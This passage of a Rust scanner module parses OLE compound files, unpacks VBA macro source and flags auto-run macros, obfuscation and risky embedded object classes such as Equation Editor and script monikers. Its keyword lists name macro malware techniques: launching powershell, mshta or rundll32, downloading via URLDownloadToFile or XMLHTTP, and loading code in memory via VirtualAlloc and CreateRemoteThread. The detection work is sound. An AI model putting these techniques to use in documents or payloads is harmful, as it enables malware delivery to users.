//! OLE compound files: the older Office formats, `vbaProject.bin`, MSI
//! packages and Outlook messages.
//!
//! The container is read (FAT chains, the directory, the mini stream), and
//! then what a document hides in it: VBA macro source, which is stored
//! compressed; embedded files; Excel 4.0 macro sheets; and the object
//! classes that load remote or legacy components.

use crate::formats::{Cx, MAX_ITEM, runs_when_opened, shown};
use crate::severity::Severity::{High, Info, Low, Med};
use crate::util::{human_size, offset_in};
use memchr::memmem;

const CHECK: &str = "ole";
const MAGIC: [u8; 8] = [0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1];
/// Chain terminators and markers are at and above this sector number.
const MAX_REGULAR: u32 = 0xffff_fffa;
const NO_STREAM: u32 = 0xffff_ffff;
const MAX_DIR_ENTRIES: usize = 16_384;
/// Most VBA source kept from one document.
const MAX_SOURCE: usize = 8 << 20;
/// Size of the compound file header, and of one directory entry.
const HEADER: usize = 512;
const DIR_ENTRY: usize = 128;
/// What the evidence calls the bytes a check was given, when they are
/// content found inside the file and not the file itself.
const INNER: &str = crate::evidence::HERE;

/// Note that the finding just added read `len` bytes at `offset` of `data`,
/// the bytes the check was given: the file's own when the check runs on the
/// file, content found inside it otherwise.
fn read_at(cx: &mut Cx, data: &[u8], part: &str, offset: usize, len: usize) {
    if cx.depth == 0 {
        cx.out.read(part, offset, len);
    } else {
        cx.out.read_inner(INNER, part, data, offset, len);
    }
}

pub fn is_ole(data: &[u8]) -> bool {
    data.len() >= 512 && data[..8] == MAGIC
}

fn u16_at(data: &[u8], at: usize) -> Option<u16> {
    Some(u16::from_le_bytes(data.get(at..at + 2)?.try_into().ok()?))
}

fn u32_at(data: &[u8], at: usize) -> Option<u32> {
    Some(u32::from_le_bytes(data.get(at..at + 4)?.try_into().ok()?))
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub enum EntryKind {
    Storage,
    Stream,
    Root,
}

#[derive(Clone, Debug)]
pub struct DirEntry {
    pub name: String,
    /// Names from the root down, joined with `/`.
    pub path: String,
    pub kind: EntryKind,
    pub clsid: [u8; 16],
    start: u32,
    pub size: u64,
    left: u32,
    right: u32,
    child: u32,
    /// Its number in the directory, and where its 128 bytes are in the
    /// file.
    id: usize,
    at: Option<usize>,
}

impl DirEntry {
    /// The entry's path, or its name when it has none (the root).
    fn label(&self) -> &str {
        if self.path.is_empty() {
            &self.name
        } else {
            &self.path
        }
    }
}

/// A parsed compound file.
pub struct Cfb<'a> {
    data: &'a [u8],
    sector: usize,
    mini_sector: usize,
    mini_cutoff: u64,
    fat: Vec<u32>,
    mini_fat: Vec<u32>,
    mini_stream: Vec<u8>,
    pub entries: Vec<DirEntry>,
}

impl<'a> Cfb<'a> {
    fn sector_bytes(&self, n: u32) -> Option<&'a [u8]> {
        let start = (n as usize).checked_add(1)?.checked_mul(self.sector)?;
        self.data.get(start..start.checked_add(self.sector)?)
    }

    /// The sectors of a chain. A chain that loops or runs past the table
    /// ends where it goes wrong.
    fn chain(table: &[u32], start: u32, most: usize) -> Vec<u32> {
        let mut out = Vec::new();
        let mut next = start;
        while next < MAX_REGULAR && (next as usize) < table.len() && out.len() < most {
            out.push(next);
            next = table[next as usize];
        }
        out
    }

    fn read_chain(&self, start: u32, size: usize) -> Vec<u8> {
        let mut out = Vec::with_capacity(size.min(1 << 20));
        for n in Self::chain(&self.fat, start, size.div_ceil(self.sector)) {
            match self.sector_bytes(n) {
                Some(bytes) => out.extend_from_slice(bytes),
                None => break,
            }
        }
        out.truncate(size);
        out
    }

    pub fn parse(data: &'a [u8]) -> Option<Cfb<'a>> {
        if !is_ole(data) {
            return None;
        }
        let sector = match u16_at(data, 0x1e)? {
            9 => 512,
            12 => 4096,
            _ => return None,
        };
        let mini_sector = match u16_at(data, 0x20)? {
            shift @ 1..=9 => 1usize << shift,
            _ => 64,
        };
        let sectors = data.len() / sector + 1;
        let per_sector = sector / 4;
        let mut cfb = Cfb {
            data,
            sector,
            mini_sector,
            mini_cutoff: u64::from(u32_at(data, 0x38)?),
            fat: Vec::new(),
            mini_fat: Vec::new(),
            mini_stream: Vec::new(),
            entries: Vec::new(),
        };

        // The FAT's own sectors: 109 in the header, the rest in DIFAT sectors.
        let mut fat_sectors: Vec<u32> = (0..109)
            .filter_map(|i| u32_at(data, 0x4c + i * 4))
            .take_while(|&n| n < MAX_REGULAR)
            .collect();
        let mut difat = u32_at(data, 0x44)?;
        let mut hops = 0;
        while difat < MAX_REGULAR && hops < sectors {
            let Some(bytes) = cfb.sector_bytes(difat) else {
                break;
            };
            for i in 0..per_sector - 1 {
                match u32_at(bytes, i * 4) {
                    Some(n) if n < MAX_REGULAR => fat_sectors.push(n),
                    _ => {}
                }
            }
            difat = u32_at(bytes, (per_sector - 1) * 4)?;
            hops += 1;
        }
        fat_sectors.truncate(sectors);
        for n in fat_sectors {
            let Some(bytes) = cfb.sector_bytes(n) else {
                continue;
            };
            cfb.fat.extend(
                bytes
                    .as_chunks::<4>()
                    .0
                    .iter()
                    .map(|b| u32::from_le_bytes(*b)),
            );
        }

        let dir_start = u32_at(data, 0x30)?;
        let directory = cfb.read_chain(dir_start, MAX_DIR_ENTRIES * DIR_ENTRY);
        let dir_sectors = Cfb::chain(
            &cfb.fat,
            dir_start,
            (MAX_DIR_ENTRIES * DIR_ENTRY).div_ceil(sector),
        );
        for (id, raw) in directory.as_chunks::<DIR_ENTRY>().0.iter().enumerate() {
            // A sector holds a whole number of entries, so an entry is in
            // one piece in the file. Its place is kept only when the file
            // has the entry's bytes there.
            let at = dir_sectors
                .get(id * DIR_ENTRY / sector)
                .and_then(|&n| {
                    (n as usize)
                        .checked_add(1)?
                        .checked_mul(sector)?
                        .checked_add(id * DIR_ENTRY % sector)
                })
                .filter(|&at| {
                    at.checked_add(DIR_ENTRY).and_then(|end| data.get(at..end)) == Some(&raw[..])
                });
            let kind = match raw[0x42] {
                1 => EntryKind::Storage,
                2 => EntryKind::Stream,
                5 => EntryKind::Root,
                _ => {
                    // An unused slot keeps its index.
                    cfb.entries.push(DirEntry {
                        name: String::new(),
                        path: String::new(),
                        kind: EntryKind::Stream,
                        clsid: [0; 16],
                        start: NO_STREAM,
                        size: 0,
                        left: NO_STREAM,
                        right: NO_STREAM,
                        child: NO_STREAM,
                        id,
                        at,
                    });
                    continue;
                }
            };
            let name_len = usize::from(u16_at(raw, 0x40)?).clamp(2, 64) - 2;
            let name: String = char::decode_utf16(
                raw[..name_len]
                    .as_chunks::<2>()
                    .0
                    .iter()
                    .map(|b| u16::from_le_bytes(*b)),
            )
            .map(|c| c.unwrap_or('?'))
            .collect();
            let mut size = u64::from(u32_at(raw, 0x78)?);
            if sector == 4096 {
                size |= u64::from(u32_at(raw, 0x7c)?) << 32;
            }
            let mut clsid = [0u8; 16];
            clsid.copy_from_slice(&raw[0x50..0x60]);
            cfb.entries.push(DirEntry {
                name,
                path: String::new(),
                kind,
                clsid,
                start: u32_at(raw, 0x74)?,
                size,
                left: u32_at(raw, 0x44)?,
                right: u32_at(raw, 0x48)?,
                child: u32_at(raw, 0x4c)?,
                id,
                at,
            });
        }
        if cfb.entries.first()?.kind != EntryKind::Root {
            return None;
        }

        // Paths: walk each storage's tree of children. Every entry is
        // visited once, so a tree made to loop cannot hold the walk.
        let mut seen = vec![false; cfb.entries.len()];
        seen[0] = true;
        let mut stack: Vec<(u32, String)> = vec![(cfb.entries[0].child, String::new())];
        while let Some((id, parent)) = stack.pop() {
            let Some(entry) = cfb.entries.get(id as usize) else {
                continue;
            };
            if std::mem::replace(&mut seen[id as usize], true) {
                continue;
            }
            let path = if parent.is_empty() {
                entry.name.clone()
            } else {
                format!("{parent}/{}", entry.name)
            };
            stack.push((entry.left, parent.clone()));
            stack.push((entry.right, parent));
            if entry.kind == EntryKind::Storage {
                stack.push((entry.child, path.clone()));
            }
            cfb.entries[id as usize].path = path;
        }

        let root = cfb.entries[0].clone();
        let mini_fat_sectors = Cfb::chain(&cfb.fat, u32_at(data, 0x3c)?, sectors);
        for n in mini_fat_sectors {
            if let Some(bytes) = cfb.sector_bytes(n) {
                cfb.mini_fat.extend(
                    bytes
                        .as_chunks::<4>()
                        .0
                        .iter()
                        .map(|b| u32::from_le_bytes(*b)),
                );
            }
        }
        cfb.mini_stream = cfb.read_chain(root.start, (root.size as usize).min(data.len()));
        Some(cfb)
    }

    /// The streams, each with its path.
    pub fn streams(&self) -> impl Iterator<Item = &DirEntry> {
        self.entries
            .iter()
            .filter(|e| e.kind == EntryKind::Stream && !e.path.is_empty())
    }

    pub fn stream(&self, path: &str) -> Option<&DirEntry> {
        self.streams().find(|e| e.path.eq_ignore_ascii_case(path))
    }

    /// A stream's bytes, at most `limit` of them.
    pub fn read(&self, entry: &DirEntry, limit: usize) -> Vec<u8> {
        let size = (entry.size.min(limit as u64) as usize).min(self.data.len());
        if entry.size >= self.mini_cutoff {
            return self.read_chain(entry.start, size);
        }
        let mut out = Vec::with_capacity(size);
        for n in Self::chain(&self.mini_fat, entry.start, size.div_ceil(self.mini_sector)) {
            let start = n as usize * self.mini_sector;
            match self.mini_stream.get(start..start + self.mini_sector) {
                Some(bytes) => out.extend_from_slice(bytes),
                None => {
                    out.extend_from_slice(self.mini_stream.get(start..).unwrap_or_default());
                    break;
                }
            }
        }
        out.truncate(size);
        out
    }

    /// Where `len` bytes at `pos` of a chain's content are, counted in
    /// bytes of the chain's own sectors, when the sectors that hold them
    /// follow one another.
    fn run(table: &[u32], start: u32, unit: usize, pos: usize, len: usize) -> Option<usize> {
        let last = pos.checked_add(len)?.checked_sub(1)? / unit;
        let chain = Self::chain(table, start, last.checked_add(1)?);
        let sectors = chain.get(pos / unit..=last)?;
        // A sector number in a chain is under `MAX_REGULAR`: adding one
        // cannot wrap.
        if !sectors
            .windows(2)
            .all(|w| w[0].checked_add(1) == Some(w[1]))
        {
            return None;
        }
        (*sectors.first()? as usize)
            .checked_mul(unit)?
            .checked_add(pos % unit)
    }

    /// The file offset of `len` bytes at `pos` of a stream, when they lie
    /// in one run in the file. `bytes` is the stream as [`Cfb::read`] gave
    /// it: the offset is given only when the file has the same bytes there.
    fn stream_offset(
        &self,
        entry: &DirEntry,
        bytes: &[u8],
        pos: usize,
        len: usize,
    ) -> Option<usize> {
        let want = bytes.get(pos..pos.checked_add(len)?)?;
        let in_sectors = if entry.size >= self.mini_cutoff {
            Self::run(&self.fat, entry.start, self.sector, pos, len)?
        } else {
            // A small stream is a run of the mini stream, which is itself
            // a chain of sectors.
            let in_mini = Self::run(&self.mini_fat, entry.start, self.mini_sector, pos, len)?;
            let root = self.entries.first()?;
            Self::run(&self.fat, root.start, self.sector, in_mini, len)?
        };
        // The header takes the place of one sector in front of sector 0.
        let at = in_sectors.checked_add(self.sector)?;
        (self.data.get(at..at.checked_add(len)?)? == want).then_some(at)
    }

    /// Note that the finding just added read this entry of the directory.
    fn read_entry(&self, entry: &DirEntry, cx: &mut Cx) {
        let part = format!("directory entry {} ({})", entry.id, entry.label());
        match entry.at {
            Some(at) => read_at(cx, self.data, &part, at, DIR_ENTRY),
            None => cx.out.field(part),
        }
    }

    /// Note that the finding just added read `len` bytes at `pos` of a
    /// stream, `bytes` being the stream as read: at their place in the file
    /// when they lie in one run there, as the stream's content otherwise.
    fn read_stream(
        &self,
        entry: &DirEntry,
        bytes: &[u8],
        part: &str,
        pos: usize,
        len: usize,
        cx: &mut Cx,
    ) {
        match self.stream_offset(entry, bytes, pos, len) {
            Some(at) => read_at(
                cx,
                self.data,
                &format!("{part} in stream {}", entry.path),
                at,
                len,
            ),
            None => cx
                .out
                .read_inner(&format!("stream {}", entry.path), part, bytes, pos, len),
        }
    }
}

/// `{00020906-0000-0000-C000-000000000046}` for a class identifier as stored.
pub fn clsid_text(c: &[u8; 16]) -> String {
    format!(
        "{{{:02X}{:02X}{:02X}{:02X}-{:02X}{:02X}-{:02X}{:02X}-{:02X}{:02X}-{:02X}{:02X}{:02X}{:02X}{:02X}{:02X}}}",
        c[3],
        c[2],
        c[1],
        c[0],
        c[5],
        c[4],
        c[7],
        c[6],
        c[8],
        c[9],
        c[10],
        c[11],
        c[12],
        c[13],
        c[14],
        c[15]
    )
}

const fn clsid(d1: u32, d2: u16, d3: u16, d4: [u8; 8]) -> [u8; 16] {
    let a = d1.to_le_bytes();
    let b = d2.to_le_bytes();
    let c = d3.to_le_bytes();
    [
        a[0], a[1], a[2], a[3], b[0], b[1], c[0], c[1], d4[0], d4[1], d4[2], d4[3], d4[4], d4[5],
        d4[6], d4[7],
    ]
}

const OLE_TAIL: [u8; 8] = [0xc0, 0, 0, 0, 0, 0, 0, 0x46];

/// Object classes worth a line wherever their identifier is stored: in a
/// directory entry, in an `\x01Ole` stream, in an RTF object.
pub const NOTABLE_CLASSES: [([u8; 16], crate::severity::Severity, &str); 8] = [
    (
        clsid(0x0002_ce02, 0, 0, OLE_TAIL),
        High,
        "Equation Editor 3.0 object: a retired component with memory-corruption flaws (CVE-2017-11882, CVE-2018-0802) that documents still reach",
    ),
    (
        clsid(0x0000_0300, 0, 0, OLE_TAIL),
        High,
        "OLE link object (StdOleLink): it fetches and activates content from a remote address when the document opens",
    ),
    (
        clsid(
            0x79ea_c9e0,
            0xbaf9,
            0x11ce,
            [0x8c, 0x82, 0x00, 0xaa, 0x00, 0x4b, 0xa9, 0x0b],
        ),
        Med,
        "URL moniker: an object bound to a web address",
    ),
    (
        clsid(
            0x0629_0bd3,
            0x48aa,
            0x11d2,
            [0x84, 0x32, 0x00, 0x60, 0x08, 0xc3, 0xfb, 0xfc],
        ),
        High,
        "script moniker: an object that runs a scriptlet",
    ),
    (
        clsid(
            0xecab_b0c7,
            0x7f19,
            0x11d2,
            [0x97, 0x8e, 0x00, 0x00, 0xf8, 0x75, 0x7e, 0x2a],
        ),
        High,
        "SOAP moniker: an object that fetches and compiles a remote service description (CVE-2017-8759)",
    ),
    (
        clsid(
            0x3050_f4d8,
            0x98b5,
            0x11cf,
            [0xbb, 0x82, 0x00, 0xaa, 0x00, 0xbd, 0xce, 0x0b],
        ),
        High,
        "HTML application (hta) object: script with full user rights",
    ),
    (
        clsid(
            0xf20d_a720,
            0xc02f,
            0x11ce,
            [0x92, 0x7b, 0x08, 0x00, 0x09, 0x5a, 0xe3, 0x40],
        ),
        Low,
        "Packager object: a file carried inside the document",
    ),
    (
        clsid(0x0000_0309, 0, 0, OLE_TAIL),
        Med,
        "composite moniker: an object assembled from several others, as link exploits do",
    ),
];

/// Report each notable class whose identifier appears in `data`.
pub fn check_classes(data: &[u8], cx: &mut Cx) {
    classes(data, None, cx);
}

/// As [`check_classes`]. `entries` is given when `data` is what [`check`]
/// was given, with the directory entries read from it: the identifier is
/// then shown at its place there, and named when it is an entry's CLSID.
fn classes(data: &[u8], entries: Option<&[DirEntry]>, cx: &mut Cx) {
    for (id, severity, what) in &NOTABLE_CLASSES {
        let Some(at) = memmem::find(data, id) else {
            continue;
        };
        cx.add(
            *severity,
            "ole-class",
            CHECK,
            format!("{what} {}", clsid_text(id)),
        );
        // Without the entries the caller knows what `data` is, and notes
        // where the identifier is in it.
        let Some(entries) = entries else {
            continue;
        };
        let part = entries
            .iter()
            .find(|e| e.at.and_then(|entry| entry.checked_add(0x50)) == Some(at))
            .map_or_else(
                || "class identifier".to_string(),
                |e| format!("CLSID of directory entry {} ({})", e.id, e.label()),
            );
        if cx.depth == 0 {
            cx.out.at(&part, at, id.len());
        } else {
            cx.out.read_inner(INNER, &part, data, at, id.len());
        }
    }
}

/// Undo the compression VBA uses for module source (MS-OVBA 2.4.1).
/// Returns what could be decompressed, at most `limit` bytes of it; damage
/// ends the output early.
pub fn vba_decompress(data: &[u8], limit: usize) -> Vec<u8> {
    let mut out = vba_chunks(data, limit);
    out.truncate(limit);
    out
}

/// The chunks of a compressed container, until `limit` bytes are out or
/// the data is damaged. The last chunk may run past `limit`.
fn vba_chunks(data: &[u8], limit: usize) -> Vec<u8> {
    let mut out = Vec::new();
    if data.first() != Some(&1) {
        return out;
    }
    let mut pos = 1;
    while let Some(header) = u16_at(data, pos) {
        if out.len() >= limit {
            break;
        }
        let size = usize::from(header & 0x0fff) + 3;
        let end = (pos + size).min(data.len());
        pos += 2;
        let chunk_start = out.len();
        if header & 0x8000 == 0 {
            // A chunk stored as it is: 4096 bytes.
            let raw_end = (pos + 4096).min(data.len());
            out.extend_from_slice(&data[pos..raw_end]);
            pos = raw_end;
            continue;
        }
        while pos < end {
            let flags = data[pos];
            pos += 1;
            for bit in 0..8 {
                if pos >= end {
                    break;
                }
                if flags & (1 << bit) == 0 {
                    out.push(data[pos]);
                    pos += 1;
                    continue;
                }
                let Some(token) = u16_at(data, pos) else {
                    return out;
                };
                pos += 2;
                let done = out.len() - chunk_start;
                if done == 0 {
                    return out;
                }
                // The split between offset and length moves as the chunk fills.
                let bits = (usize::BITS - (done - 1).leading_zeros()).clamp(4, 12);
                let length_mask = 0xffffu16 >> bits;
                let length = usize::from(token & length_mask) + 3;
                let offset = usize::from(token >> (16 - bits)) + 1;
                if offset > done {
                    return out;
                }
                for _ in 0..length {
                    out.push(out[out.len() - offset]);
                }
            }
        }
        pos = end;
    }
    out
}

/// Every module's source in a stream. A module stream holds compiled code
/// first and the compressed source after it, which starts with the word
/// `Attribute`: after the container's three header bytes and one flag
/// byte, that word's first eight letters are stored as they are.
///
/// `budget` is the most source, in bytes, that all the modules together may
/// unpack to: a stream of markers that each unpack to megabytes must not
/// fill memory.
///
/// Each source comes with the offset in the stream of its compressed form.
fn module_sources(stream: &[u8], budget: usize) -> Vec<(usize, Vec<u8>)> {
    let mut sources = Vec::new();
    let mut left = budget;
    let mut from = 0;
    // A stream made of nothing but markers must not buy a decompression each.
    let mut tries = 0;
    while let Some(found) = memmem::find(&stream[from..], b"\x00Attribut") {
        let at = from + found;
        from = at + 1;
        if at < 3 || stream[at - 3] != 1 {
            continue;
        }
        tries += 1;
        if tries > 64 || left == 0 {
            break;
        }
        let source = vba_decompress(&stream[at - 3..], left);
        if source.starts_with(b"Attribute") {
            from = at + 9;
            left -= source.len().min(left);
            sources.push((at - 3, source));
        }
    }
    sources
}

/// Where `word` first stands in `lower` as a word of its own.
fn word_at(lower: &str, word: &str) -> Option<usize> {
    let is_name = |c: char| c.is_ascii_alphanumeric() || c == '_';
    lower.match_indices(word).map(|(at, _)| at).find(|&at| {
        // A dot in front makes it a member of something else: `.Shell`
        // after `WScript` is not the Shell function.
        !lower[..at]
            .chars()
            .next_back()
            .is_some_and(|c| is_name(c) || c == '.')
            && !lower[at + word.len()..].chars().next().is_some_and(is_name)
    })
}

fn has_word(lower: &str, word: &str) -> bool {
    word_at(lower, word).is_some()
}

/// Procedure names Office calls by itself.
const AUTO_RUN: [&str; 14] = [
    "autoopen",
    "auto_open",
    "autoexec",
    "autonew",
    "autoclose",
    "auto_close",
    "document_open",
    "document_new",
    "document_close",
    "workbook_open",
    "workbook_activate",
    "workbook_beforeclose",
    "app_documentopen",
    "userform_initialize",
];
const STARTS_PROGRAMS: [&str; 12] = [
    "shell",
    "wscript.shell",
    "shell.application",
    "shellexecute",
    "shellexecutea",
    "winexec",
    "createprocessa",
    "powershell",
    "cmd.exe",
    "mshta",
    "rundll32",
    "regsvr32",
];
const FETCHES: [&str; 8] = [
    "urldownloadtofile",
    "urldownloadtofilea",
    "msxml2.xmlhttp",
    "msxml2.serverxmlhttp",
    "microsoft.xmlhttp",
    "winhttp.winhttprequest.5.1",
    "internetopena",
    "adodb.stream",
];
const WRITES_MEMORY: [&str; 9] = [
    "virtualalloc",
    "virtualallocex",
    "virtualprotect",
    "rtlmovememory",
    "writeprocessmemory",
    "createthread",
    "createremotethread",
    "ntallocatevirtualmemory",
    "enumsystemlocalesa",
];

fn present(lower: &str, words: &[&str]) -> Vec<String> {
    words
        .iter()
        .filter(|w| has_word(lower, w))
        .map(|w| w.to_string())
        .collect()
}

/// The bytes a module's compressed source starts with: the container's
/// signature byte, the first chunk's header, a flag byte and `Attribut`.
const SOURCE_START: usize = 12;

/// One module's source, and where it was read.
struct Module<'a> {
    /// The stream that holds it.
    entry: &'a DirEntry,
    text: String,
    /// True when `text` is the source byte for byte: it was valid UTF-8.
    exact: bool,
    /// Offset in the stream of the compressed source.
    packed: usize,
    /// The same place in the bytes the check was given, when the first
    /// bytes of the compressed source lie in one run there.
    packed_at: Option<usize>,
}

impl Module<'_> {
    /// What the evidence calls the module's source.
    fn label(&self) -> String {
        format!(
            "stream {}, decompressed{}",
            self.entry.path,
            if self.exact {
                ""
            } else {
                ", with the bytes that are not UTF-8 replaced"
            }
        )
    }
}

/// The source of every module, lowercased and joined, for the checks that
/// look for words in it.
struct Source<'a> {
    modules: &'a [Module<'a>],
    lower: String,
    /// Where each module's text starts in `lower`.
    starts: Vec<usize>,
}

impl Source<'_> {
    /// Note that the finding just added read the `len` bytes at `at` of
    /// `lower`: they are shown as the module's source has them. Returns
    /// the module.
    fn read(&self, part: &str, at: usize, len: usize, cx: &mut Cx) -> Option<usize> {
        let index = self.starts.partition_point(|&s| s <= at).checked_sub(1)?;
        let module = self.modules.get(index)?;
        cx.out.read_inner(
            &module.label(),
            part,
            module.text.as_bytes(),
            at - self.starts.get(index)?,
            len,
        );
        Some(index)
    }

    /// Note where the finding just added read each of `words`, and the
    /// directory entries of the streams they are in.
    fn read_words(&self, part: &str, words: &[String], cfb: &Cfb, cx: &mut Cx) {
        let mut holders: Vec<usize> = Vec::new();
        for word in words {
            let found = word_at(&self.lower, word)
                .and_then(|at| self.read(&format!("{part} {word}"), at, word.len(), cx));
            if let Some(index) = found
                && !holders.contains(&index)
            {
                holders.push(index);
            }
        }
        for module in holders.iter().filter_map(|&i| self.modules.get(i)) {
            cfb.read_entry(module.entry, cx);
        }
    }
}

/// Report what macro source does.
fn check_macros(modules: &[Module], cfb: &Cfb, cx: &mut Cx) {
    if modules.is_empty() {
        return;
    }
    let mut lower = String::new();
    let mut starts = Vec::with_capacity(modules.len());
    let mut lines = 0;
    for module in modules {
        cx.pool.derived(&format!(
            "macro source, module {}",
            shown(&module.entry.name)
        ));
        cx.pool.push(&module.text);
        lines += module.text.lines().filter(|l| !l.trim().is_empty()).count();
        starts.push(lower.len());
        lower.push_str(&module.text.to_ascii_lowercase());
        lower.push('\n');
    }
    let source = Source {
        modules,
        lower,
        starts,
    };
    let lower = source.lower.as_str();
    let names: Vec<String> = modules.iter().map(|m| shown(&m.entry.name)).collect();
    cx.add(
        Med,
        "office-macro",
        CHECK,
        format!(
            "VBA macros: {} modules, {lines} lines ({})",
            modules.len(),
            names.join(", ")
        ),
    );
    cx.out.measured(format!(
        "{} module(s) with source, {lines} line(s) of it that are not blank; any macro source is reported",
        modules.len()
    ));
    for module in modules {
        cx.out.field(format!(
            "module {}: {} bytes of source, stored compressed from offset {} of stream {}",
            module.entry.name,
            module.text.len(),
            module.packed,
            module.entry.path
        ));
        cfb.read_entry(module.entry, cx);
        if let Some(at) = module.packed_at {
            read_at(
                cx,
                cfb.data,
                &format!(
                    "start of the compressed source in stream {}",
                    module.entry.path
                ),
                at,
                SOURCE_START,
            );
        }
    }
    let auto: Vec<String> = AUTO_RUN
        .iter()
        .filter(|name| has_word(lower, name))
        .map(|name| name.to_string())
        .collect();
    let starts = present(lower, &STARTS_PROGRAMS);
    let fetches = present(lower, &FETCHES);
    let memory = present(lower, &WRITES_MEMORY);
    let acts = !starts.is_empty() || !fetches.is_empty() || !memory.is_empty();
    if !auto.is_empty() {
        cx.add(
            if acts { High } else { Med },
            "macro-autorun",
            CHECK,
            format!(
                "macro that runs by itself when the document is opened or closed: {}",
                auto.join(", ")
            ),
        );
        source.read_words("procedure name", &auto, cfb, cx);
    }
    if !starts.is_empty() {
        cx.add(
            High,
            "macro-exec",
            CHECK,
            format!("macro starts programs: {}", starts.join(", ")),
        );
        source.read_words("keyword", &starts, cfb, cx);
    }
    if !fetches.is_empty() {
        cx.add(
            High,
            "macro-download",
            CHECK,
            format!("macro fetches or writes files: {}", fetches.join(", ")),
        );
        source.read_words("keyword", &fetches, cfb, cx);
    }
    if !memory.is_empty() {
        cx.add(
            High,
            "macro-memory",
            CHECK,
            format!(
                "macro calls Windows memory and thread functions, as an in-memory code loader does: {}",
                memory.join(", ")
            ),
        );
        source.read_words("keyword", &memory, cfb, cx);
    }
    let char_codes = lower.matches("chr(").count()
        + lower.matches("chrw(").count()
        + lower.matches("chr$(").count();
    if char_codes >= 20 || has_word(lower, "strreverse") || has_word(lower, "callbyname") {
        cx.add(
            Med,
            "macro-obfuscation",
            CHECK,
            format!(
                "macro builds its strings at run time ({char_codes} character-code calls{}{})",
                if has_word(lower, "strreverse") {
                    ", StrReverse"
                } else {
                    ""
                },
                if has_word(lower, "callbyname") {
                    ", CallByName"
                } else {
                    ""
                }
            ),
        );
        cx.out.measured(format!(
            "{char_codes} call(s) of Chr, ChrW or Chr$ in the source of all modules; 20 or more are reported, and so is any use of StrReverse or CallByName"
        ));
        let first_call = ["chr(", "chrw(", "chr$("]
            .iter()
            .filter_map(|call| Some((lower.find(call)?, call.len())))
            .min();
        let first_call =
            first_call.and_then(|(at, len)| source.read("first character-code call", at, len, cx));
        let words: Vec<String> = ["strreverse", "callbyname"]
            .iter()
            .filter(|word| has_word(lower, word))
            .map(|word| word.to_string())
            .collect();
        source.read_words("keyword", &words, cfb, cx);
        if words.is_empty()
            && let Some(module) = first_call.and_then(|index| modules.get(index))
        {
            cfb.read_entry(module.entry, cx);
        }
    }
}

/// The file an `\x01Ole10Native` stream carries: (name, content).
pub(crate) fn packaged_file(stream: &[u8]) -> Option<(String, &[u8])> {
    let cstr = |at: usize| {
        let len = stream.get(at..)?.iter().take(1024).position(|&b| b == 0)?;
        Some((
            String::from_utf8_lossy(&stream[at..at + len]).into_owned(),
            at + len + 1,
        ))
    };
    // Total size, a flags word, the label, then the file's original path.
    let (label, next) = cstr(6)?;
    let (path, next) = cstr(next)?;
    let temp_len = u32_at(stream, next + 4)? as usize;
    let size_at = next.checked_add(8)?.checked_add(temp_len)?;
    let size = u32_at(stream, size_at)? as usize;
    let content = stream.get(size_at + 4..)?;
    let content = &content[..size.min(content.len())];
    let name = if path.is_empty() { label } else { path };
    Some((name, content))
}

/// A BOUNDSHEET record of the workbook stream.
struct Sheet {
    name: String,
    /// The record's sheet type (`dt`) and hidden state (`hsState`) bytes.
    kind: u8,
    state: u8,
    /// Where the record is in the stream, and its length with its header.
    at: usize,
    len: usize,
}

impl Sheet {
    /// An Excel 4.0 macro sheet.
    fn is_macro(&self) -> bool {
        self.kind == 1
    }

    fn hidden(&self) -> bool {
        self.state & 3 != 0
    }
}

/// Excel sheets from the workbook stream's BOUNDSHEET records. Also where
/// the record that says the workbook is encrypted (FILEPASS) is, as offset
/// and length.
fn excel_sheets(workbook: &[u8]) -> (Vec<Sheet>, Option<(usize, usize)>) {
    let mut sheets = Vec::new();
    let mut encrypted = None;
    let mut pos = 0;
    for _ in 0..100_000 {
        let (Some(id), Some(len)) = (u16_at(workbook, pos), u16_at(workbook, pos + 2)) else {
            break;
        };
        let body = workbook
            .get(pos + 4..pos + 4 + usize::from(len))
            .unwrap_or_default();
        match id {
            0x002f => encrypted = Some((pos, 4 + body.len())),
            0x0085 if body.len() >= 8 => {
                let chars = usize::from(body[6]);
                let name = if body[7] & 1 == 0 {
                    String::from_utf8_lossy(body.get(8..8 + chars).unwrap_or_default()).into_owned()
                } else {
                    String::from_utf16_lossy(
                        &body
                            .get(8..8 + chars * 2)
                            .unwrap_or_default()
                            .as_chunks::<2>()
                            .0
                            .iter()
                            .map(|b| u16::from_le_bytes(*b))
                            .collect::<Vec<_>>(),
                    )
                };
                sheets.push(Sheet {
                    name,
                    kind: body[5],
                    state: body[4],
                    at: pos,
                    len: 4 + body.len(),
                });
            }
            // End of the workbook globals.
            0x000a => break,
            _ => {}
        }
        pos += 4 + usize::from(len);
    }
    (sheets, encrypted)
}

pub fn check(data: &[u8], cx: &mut Cx) {
    let Some(cfb) = Cfb::parse(data) else {
        cx.add(
            Low,
            "ole-damaged",
            CHECK,
            "starts like an OLE compound file, but its directory cannot be read (cut short, or damaged on purpose)",
        );
        if let (Some(shift), Some(fats), Some(directory)) =
            (u16_at(data, 0x1e), u32_at(data, 0x2c), u32_at(data, 0x30))
        {
            cx.out.field(format!(
                "header fields: Sector Shift {shift} (9 and 12 are read), Number of FAT Sectors {fats}, First Directory Sector Location {directory}; the content is {} bytes long",
                data.len()
            ));
        }
        read_at(cx, data, "compound file header", 0, HEADER);
        classes(data, Some(&[]), cx);
        return;
    };
    let streams: Vec<&DirEntry> = cfb.streams().collect();
    let named = |name: &str| {
        streams
            .iter()
            .copied()
            .find(|s| s.name.eq_ignore_ascii_case(name))
    };
    let root_class = clsid_text(&cfb.entries[0].clsid);
    // What the file is, and the directory entry that says so.
    let (what, told_by) = if root_class.starts_with("{000C108") {
        ("Windows Installer package", cfb.entries.first())
    } else if let Some(entry) = named("WordDocument") {
        ("Word document", Some(entry))
    } else if let Some(entry) = named("Workbook").or_else(|| named("Book")) {
        ("Excel workbook", Some(entry))
    } else if let Some(entry) = named("PowerPoint Document") {
        ("PowerPoint presentation", Some(entry))
    } else if let Some(entry) = streams
        .iter()
        .copied()
        .find(|s| s.name.starts_with("__substg1.0_"))
    {
        ("Outlook message", Some(entry))
    } else if let Some(entry) = streams
        .iter()
        .copied()
        .find(|s| s.path.to_ascii_lowercase().contains("vba/"))
    {
        ("VBA project", Some(entry))
    } else {
        ("OLE compound file", None)
    };
    cx.add(
        Info,
        "ole-info",
        CHECK,
        format!("{what}: {} streams", streams.len()),
    );
    cx.out.measured(format!(
        "{} stream(s) reached from the root entry, in a directory of {} entries (at most {MAX_DIR_ENTRIES} are read)",
        streams.len(),
